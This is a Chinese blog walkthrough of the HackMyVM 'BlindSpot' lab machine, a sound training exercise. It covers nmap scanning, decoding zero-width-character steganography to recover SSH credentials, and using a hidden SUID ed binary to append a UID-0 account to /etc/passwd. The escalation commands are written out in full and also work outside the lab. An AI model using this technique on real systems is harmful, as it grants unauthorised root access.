+++
date = '2026-12-20T18:50:20+08:00'
draft = false
title = '[HMV]BlindSpot渗透记录'
tags = ['渗透','HackMyVM','隐写']
categories = ["靶机渗透"]
+++

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/BlindSpot/banner.avif)

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.39

```shell
┌──(kali㉿kali)-[~/BlindSpot]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.39     00:0c:29:e2:fe:32       VMware, Inc.
10.10.10.254    00:50:56:ed:44:c5       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.007 seconds (127.55 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/BlindSpot]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.39    
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-20 18:57 +0800
Nmap scan report for 10.10.10.39
Host is up (0.00085s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 1.90 seconds
```

详细扫描, 发现80端口是基于python3的Werkzeug服务器

```shell
┌──(kali㉿kali)-[~/BlindSpot]
└─$ nmap -Pn -sT -sV -sC -O -p22,80,1 10.10.10.39
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-20 18:58 +0800
Nmap scan report for 10.10.10.39
Host is up (0.00049s latency).

PORT   STATE  SERVICE VERSION
1/tcp  closed tcpmux
22/tcp open   ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open   http    Werkzeug httpd 3.1.8 (Python 3.14.3)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
|_http-server-header: Werkzeug/3.1.8 Python/3.14.3
MAC Address: 00:0C:29:E2:FE:32 (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/20%OT=22%CT=1%CU=32864%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B27B4CB%P=x86_64-pc-linux-gnu)SEQ(SP=101%GCD=1%ISR=10D%TI=Z%CI=Z%TS
OS:=22)SEQ(SP=105%GCD=1%ISR=108%TI=Z%CI=Z%TS=22)SEQ(SP=105%GCD=1%ISR=10C%TI
OS:=Z%CI=Z%TS=21)SEQ(SP=106%GCD=1%ISR=108%TI=Z%CI=Z%II=I%TS=21)SEQ(SP=106%G
OS:CD=1%ISR=10C%TI=Z%CI=Z%TS=21)OPS(O1=M5B4ST11NW9%O2=M5B4ST11NW9%O3=M5B4NN
OS:T11NW9%O4=M5B4ST11NW9%O5=M5B4ST11NW9%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=
OS:FE88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW9%CC=Y%
OS:Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40
OS:%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=
OS:%RD=B1C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=
OS:Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164
OS:%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.47 seconds
```

漏洞扫描, 没有发现

```shell
┌──(kali㉿kali)-[~/BlindSpot]
└─$ nmap -Pn --script=vuln -p22,80 10.10.10.39
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-20 18:58 +0800
Stats: 0:08:22 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 98.52% done; ETC: 19:07 (0:00:07 remaining)
Nmap scan report for 10.10.10.39
Host is up (0.00044s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-slowloris-check:
|   VULNERABLE:
|   Slowloris DOS attack
|     State: LIKELY VULNERABLE
|     IDs:  CVE:CVE-2007-6750
|       Slowloris tries to keep many connections to the target web server open and hold
|       them open as long as possible.  It accomplishes this by opening connections to
|       the target web server and sending a partial request. By doing so, it starves
|       the http server's resources causing Denial Of Service.
|
|     Disclosure date: 2009-09-17
|     References:
|       http://ha.ckers.org/slowloris/
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-6750
MAC Address: 00:0C:29:E2:FE:32 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 521.54 seconds
```

## Unicode 零宽字符隐写

浏览器访问80端口, 只有一行文字, 告诉我们Flag不在这里

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/BlindSpot/80%E7%AB%AF%E5%8F%A3.avif)

这个页面算上空格一共有16个ASCII字符, 按理来说Content-Length应该是16, 而这里却是616, 说明页面中一定有不可见字符

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/BlindSpot/%E5%AD%97%E8%8A%82%E6%95%B0%E4%B8%8D%E7%AC%A6.avif)

以十六进制形式查看网站内容, 发现反复出现的十六进制数据

```shell
┌──(kali㉿kali)-[~/BlindSpot]
└─$ curl -s http://10.10.10.39/ | xxd
00000000: 466c 6167 2069 7320 6e6f 7420 6865 7265  Flag is not here
00000010: e280 8be2 808d e280 8de2 808b e280 8be2  ................
00000020: 808d e280 8de2 808b e280 8be2 808d e280  ................
00000030: 8de2 808b e280 8de2 808d e280 8be2 808b  ................
00000040: e280 8be2 808d e280 8de2 808b e280 8be2  ................
00000050: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000060: 8de2 808b e280 8be2 808d e280 8de2 808d  ................
00000070: e280 8be2 808d e280 8de2 808d e280 8de2  ................
00000080: 808b e280 8de2 808d e280 8be2 808b e280  ................
00000090: 8de2 808d e280 8be2 808b e280 8be2 808d  ................
000000a0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000000b0: 808d e280 8de2 808b e280 8be2 808d e280  ................
000000c0: 8de2 808d e280 8be2 808d e280 8de2 808b  ................
000000d0: e280 8be2 808b e280 8de2 808d e280 8be2  ................
000000e0: 808b e280 8be2 808d e280 8be2 808b e280  ................
000000f0: 8de2 808d e280 8be2 808d e280 8be2 808d  ................
00000100: e280 8be2 808b e280 8de2 808d e280 8be2  ................
00000110: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000120: 8de2 808b e280 8be2 808b e280 8de2 808b  ................
00000130: e280 8be2 808b e280 8de2 808d e280 8be2  ................
00000140: 808b e280 8be2 808d e280 8be2 808b e280  ................
00000150: 8de2 808d e280 8be2 808b e280 8de2 808d  ................
00000160: e280 8be2 808b e280 8de2 808d e280 8de2  ................
00000170: 808b e280 8de2 808b e280 8be2 808d e280  ................
00000180: 8de2 808b e280 8de2 808b e280 8be2 808d  ................
00000190: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000001a0: 808d e280 8de2 808b e280 8be2 808d e280  ................
000001b0: 8de2 808d e280 8be2 808d e280 8de2 808b  ................
000001c0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000001d0: 808b e280 8be2 808d e280 8be2 808d e280  ................
000001e0: 8de2 808d e280 8be2 808b e280 8de2 808d  ................
000001f0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
00000200: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000210: 8de2 808b e280 8be2 808b e280 8de2 808b  ................
00000220: e280 8be2 808d e280 8de2 808b e280 8de2  ................
00000230: 808d e280 8be2 808b e280 8be2 808d e280  ................
00000240: 8de2 808b e280 8be2 808d e280 8be2 808d  ................
00000250: e280 8be2 808d e280 8de2 808d e280 8de2  ................
00000260: 808d e280 8be2 808d                      ........
```

经网上查询可知这很可能是**Unicode 零宽字符隐写**

| 十六进制 | Unicode | 字符 | 名称 |
| -------- | ------- | ---- | ---- |
| E2 80 8B | U+200B | Zero Width Space（零宽空格） |
| E2 80 8D | U+200D | Zero Width Joiner（零宽连接符） |

将`E2 80 8B`视为0, `E2 80 8D`视为1, 拼接成二进制字符串, 再每8位转换为一个ASCII字符, 就可以解密信息, 使用python实现

```python
import requests

url = 'http://10.10.10.39/'
raw = requests.get(url).text

bits = ''

for c in raw:
    if c == '\u200B':
        bits += '0'
    elif c == '\u200D':
        bits += '1'

print("Binary:", bits)
result = bytes(int(bits[i: i+8], 2) for i in range(0, len(bits) - 7, 8))

print(result)
```

运行后即可解码隐写信息

```text
Binary: 01100110011011000110000101100111011110110011000101101110011101100011000100110101001100010110001000110001001100110011101001101001011011100111011001101001011100110110100101100010011011000110010101111101
b'flag{1nv151b13:invisible}'
```

使用凭据登录SSH

```shell
┌──(kali㉿kali)-[~/BlindSpot]
└─$ ssh 1nv151b13@10.10.10.39
The authenticity of host '10.10.10.39 (10.10.10.39)' can't be established.
ED25519 key fingerprint is: SHA256:xJ90oWmr5sPR2afHz9etzSdtxINmLI+JvbwgV/iCsWY
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.10.10.39' (ED25519) to the list of known hosts.
1nv151b13@10.10.10.39's password: 
              _                          
__      _____| | ___ ___  _ __ ___   ___ 
\ \ /\ / / _ \ |/ __/ _ \| '_ ` _ \ / _ \
 \ V  V /  __/ | (_| (_) | | | | | |  __/
  \_/\_/ \___|_|\___\___/|_| |_| |_|\___|

1nv151b13@BlindSpot:~$
```

读取user.txt

```shell
1nv151b13@BlindSpot:~$ ls -a
.         ..        user.txt
1nv151b13@BlindSpot:~$ cat user.txt 
flag{user-1f1ae47bd96611161d31fc093e6100ac}
```

## ed编辑器SUID提权

查看所有具有SUID位的文件

```shell
1nv151b13@BlindSpot:~$ find / -perm -u=s -type f 2>/dev/null                       
/bin/umount                                                                                                                                                            
/bin/bbsuid                                                                                                                                                            
/bin/mount                                                                                                                                                             
/usr/bin/                                                                                                                                                              
/usr/bin/expiry                                                                                                                                                        
/usr/bin/chsh                                                                                                                                                          
/usr/bin/chage                                                                     
/usr/bin/passwd                                                                                                                                                        
/usr/bin/gpasswd                                                                   
/usr/bin/sudo                                                                      
/usr/bin/chfn
```

注意我们指定了`-type f`, 但结果中却出现了`/usr/bin/`, 这说明这是一个文件名为不可见字符的文件

使用xxd查看find的输出, 发现空白处的十六进制编码为`20`, 及空格

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/BlindSpot/%E7%A9%BA%E6%A0%BC%E6%96%87%E4%BB%B6%E5%90%8D.avif)

运行后终端阻塞, 尝试输入一些Linux命令, 返回的都是?

```shell
1nv151b13@BlindSpot:/$ '/usr/bin/ '
ls
?
ls
?
whoami
?
```

尝试加上-h查看帮助, 确认该程序为`ed`编辑器

```shell
1nv151b13@BlindSpot:/$ '/usr/bin/ ' -h
GNU ed is a line-oriented text editor. It is used to create, display,
modify and otherwise manipulate text files, both interactively and via
shell scripts. A restricted version of ed, red, can only edit files in
the current directory and cannot execute shell commands. Ed is the
'standard' text editor in the sense that it is the original editor for
Unix, and thus widely available. For most purposes, however, it is
superseded by full-screen editors.

Usage: /usr/bin/  [options] [[+line] file]

The file name may be preceded by '+line', '+/RE', or '+?RE' to set the
current line to the line number specified or to the first or last line
matching the regular expression 'RE'.

Start edit by reading in 'file' if given.
If 'file' begins with a '!', read output of shell command.

The environment variable LINES can be used to set the initial window size.

Options:
  -h, --help                 display this help and exit
  -V, --version              output version information and exit
  -E, --extended-regexp      use extended regular expressions
  -G, --traditional          run in compatibility mode
  -l, --loose-exit-status    exit with 0 status even if a command fails
  -p, --prompt=STRING        use STRING as an interactive prompt
  -q, --quiet, --silent      suppress diagnostics written to stderr
  -r, --restricted           run in restricted mode
  -s, --script               suppress byte counts and '!' prompt
  -v, --verbose              be verbose; equivalent to the 'H' command
      --strip-trailing-cr    strip carriage returns at end of text lines
      --unsafe-names         allow control characters in file names

*Exit status*
0 for a normal exit, 1 for environmental problems (invalid command-line
options, memory exhausted, command failed, etc), 2 for problems with the
input file (file not found, buffer modified, I/O errors), 3 for an internal
consistency error (e.g., bug) which caused ed to panic.

Report bugs to bug-ed@gnu.org
Ed home page: http://www.gnu.org/software/ed/ed.html
General help using GNU software: http://www.gnu.org/gethelp
```

尝试直接运行bash进行提权, 但新bash还是1nv151b13, 失败

```shell
1nv151b13@BlindSpot:/$ '/usr/bin/ '
!/bin/bash

```

使用ed直接向passwd追加写新用户, 先生成密码

```shell
1nv151b13@BlindSpot:/$ openssl passwd pieyue
$1$J4GBqwQ9$7NWGYHkLMwIPC8jTZWdzK/
```

使用ed追加写入

```shell
1nv151b13@BlindSpot:/$ '/usr/bin/ ' /etc/passwd
846
a
pieyue:$1$J4GBqwQ9$7NWGYHkLMwIPC8jTZWdzK/:0:0:pieyue:/root:/bin/bash
.
W /etc/passwd
915
q
```

切换到pieyue

```shell
1nv151b13@BlindSpot:/$ su pieyue
Password: 
root@BlindSpot:/# whoami
root
```

查看rootflag

```shell
root@BlindSpot:/# cd /root; ls -a
.              ..             .bash_history  .ssh           root.txt
root@BlindSpot:~# cat root.txt 
flag{root-8083a5afb210d1ec3384979780320c1b}
```
